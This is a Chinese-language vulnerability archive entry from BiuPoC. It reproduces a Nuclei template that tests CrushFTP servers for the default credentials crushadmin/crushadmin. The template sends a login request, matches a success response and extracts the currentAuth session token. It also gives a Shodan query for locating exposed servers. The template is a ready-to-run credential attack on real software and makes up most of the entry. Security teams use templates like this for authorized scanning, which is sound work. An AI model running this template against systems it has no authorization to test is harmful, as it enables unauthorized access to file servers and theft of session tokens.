---
title: 'crushftp-default-login: CrushFTP - Default Login'
cve: ''
severity: 高危
type: ''
vendor: crushftp
product: CrushFTP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/crushftp/crushftp-default-login.yaml
biupoc_url: https://poc.biu.life/ti/Gadwt2cNm2qxQBrgj8IB8v_kJoUnWTVF19deUP7CyrXPJlkaiuJaD66a5FjYnW02kj8X-zlSscV-oG3ePOxf
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/crushftp/crushftp-default-login.yaml
- https://s4e.io/tools/crushftp-default-login-scanner
- https://projectdiscovery.io/blog/crushftp-authentication-bypass
- https://www.crushftp.com/crush11wiki/Wiki.jsp?page=CompromiseJuly2025
- https://www.exploit-db.com/exploits/52295
- https://www.huntress.com/blog/crushftp-cve-2025-31161-auth-bypass-and-post-exploitation
- https://www.crushftp.com/crush10wiki/Wiki.jsp?page=Login%20Page
- https://www.crushftp.com/crush11wiki/Wiki.jsp?page=Login%20Page
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/crushftp/crushftp-anonymous-login.yaml
- https://thehackernews.com/2025/07/hackers-exploit-critical-crushftp-flaw.html
---

# crushftp-default-login: CrushFTP - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Gadwt2cNm2qxQBrgj8IB8v_kJoUnWTVF19deUP7CyrXPJlkaiuJaD66a5FjYnW02kj8X-zlSscV-oG3ePOxf) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：CrushFTP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

CrushFTP default login credentials were discovered.

## PoC

```yaml
id: crushftp-default-login

info:
  name: CrushFTP - Default Login
  author: pussycat0x
  severity: high
  description: |
    CrushFTP default login credentials were discovered.
  classification:
    cpe: cpe:2.3:a:crushftp:crushftp:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    vendor: crushftp
    product: crushftp
    shodan-query: html:"CrushFTP"
  tags: default-login,crushftp,vuln

http:
  - raw:
      - |
        GET /WebInterface/ HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /WebInterface/function/ HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Referer: {{RootURL}}/WebInterface/login.html

        command=login&username={{username}}&password={{password}}&encoded=true&language=en&random=0.34712915617878926

    attack: pitchfork
    payloads:
      username:
        - crushadmin
      password:
        - crushadmin
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body_2
        words:
          - "<response>success</response>"

      - type: word
        part: header_2
        words:
          - "text/xml"

    extractors:
      - type: regex
        name: auth
        internal: true
        part: header_2
        group: 1
        regex:
          - 'currentAuth=([0-9a-zA-Z]+)'
# digest: 4b0a00483046022100b7fc9f1cf93c2450ca47ac0f65da59abcdce642eebc9baf3897938568e20b64b022100ba9cc8ca3850d04a4296d7fef2c37c5d15b8c0534935ae563b214b5952b35ee2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_crushftp-default-login-crushftp-default-login.yaml`](../../pocs/2025/2025_crushftp-default-login-crushftp-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/crushftp/crushftp-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/crushftp/crushftp-default-login.yaml
- https://s4e.io/tools/crushftp-default-login-scanner
- https://projectdiscovery.io/blog/crushftp-authentication-bypass
- https://www.crushftp.com/crush11wiki/Wiki.jsp?page=CompromiseJuly2025
- https://www.exploit-db.com/exploits/52295
- https://www.huntress.com/blog/crushftp-cve-2025-31161-auth-bypass-and-post-exploitation
- https://www.crushftp.com/crush10wiki/Wiki.jsp?page=Login%20Page
- https://www.crushftp.com/crush11wiki/Wiki.jsp?page=Login%20Page
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/crushftp/crushftp-anonymous-login.yaml
- https://thehackernews.com/2025/07/hackers-exploit-critical-crushftp-flaw.html
